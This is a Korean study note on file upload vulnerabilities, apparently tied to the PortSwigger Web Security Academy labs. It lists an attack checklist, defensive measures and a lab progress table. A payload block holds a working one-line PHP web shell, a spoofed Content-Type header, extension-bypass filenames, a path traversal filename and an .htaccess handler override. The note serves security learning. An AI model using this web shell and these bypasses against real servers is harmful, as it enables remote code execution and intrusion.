# 파일 업로드 취약점

- 원문 주제: File upload vulnerabilities
- 공식 랩 목록: [LABS.md](../../LABS.md#file-upload)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

업로드 파일을 **검증 없이 저장·실행**할 때, 공격자가 웹 셸(서버 스크립트)을 올려 RCE에 이르는 취약점. 방어가 있으면 Content-Type 위조, 확장자 우회, 경로 순회, 폴리글랏, 경쟁 상태로 뚫는다.

## 공격 흐름 / 체크리스트

1. 업로드 기능과, 올린 파일이 **어디에 저장되고 어떻게 접근되는지** 확인한다.
2. 서버 스크립트(.php 등)를 올려 실행되는지 본다.
3. 막히면 우회한다.
   - Content-Type만 검사 → MIME 위조
   - 확장자 블랙리스트 → `.phtml`, `.php5`, 대소문자, 이중 확장자
   - 저장 경로 고정 → 파일명에 `../`로 실행 가능 위치로
   - 내용 검사(이미지) → 폴리글랏(이미지+코드)
   - 검사 후 이동 → 경쟁 상태로 이동 전 실행
4. 웹 셸로 명령 실행.

## 자주 쓰는 페이로드

```text
# 기본 웹 셸 (shell.php)
<?php echo system($_GET['cmd']); ?>

# Content-Type 위조
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

# 확장자 우회
shell.phtml   shell.pHp   shell.php.jpg   shell.php%00.jpg

# 경로 순회 (저장 위치 탈출)
filename="../shell.php"

# .htaccess로 처리기 변경 (별도 확장자를 php로)
AddType application/x-httpd-php .l33t
```

## 방어 방법

- 업로드 파일의 확장자·MIME을 **허용 목록**으로 제한하고, 둘 다 검증한다.
- 저장 파일명을 서버가 재생성하고, 경로 순회를 차단한다.
- 업로드 디렉터리에서 **스크립트 실행을 끈다**(또는 웹 루트 밖·별도 도메인에 저장).
- 이미지 등은 재인코딩해 내장 코드를 제거한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [웹 셸 업로드를 통한 원격 코드 실행](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload) |[풀이](01-file-upload-remote-code-execution-via-web-shell-upload.md) |
| ⬜ | 🟢 초급 | [Content-Type 제한을 우회한 웹 셸 업로드](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass) |[풀이](02-file-upload-web-shell-upload-via-content-type-restriction-by.md) |
| ⬜ | 🟡 중급 | [경로 순회를 이용한 웹 셸 업로드](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal) |[풀이](03-file-upload-web-shell-upload-via-path-traversal.md) |
| ⬜ | 🟡 중급 | [확장자 블랙리스트를 우회한 웹 셸 업로드](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass) |[풀이](04-file-upload-web-shell-upload-via-extension-blacklist-bypass.md) |
| ⬜ | 🟡 중급 | [난독화한 파일 확장자를 이용한 웹 셸 업로드](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension) |[풀이](05-file-upload-web-shell-upload-via-obfuscated-file-extension.md) |
| ⬜ | 🟡 중급 | [폴리글랏 웹 셸 업로드를 통한 원격 코드 실행](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload) |[풀이](06-file-upload-remote-code-execution-via-polyglot-web-shell-upl.md) |
| ⬜ | 🔴 고급 | [경쟁 상태를 이용한 웹 셸 업로드](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition) |[풀이](07-file-upload-web-shell-upload-via-race-condition.md) |

## 참고

- [PortSwigger — File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
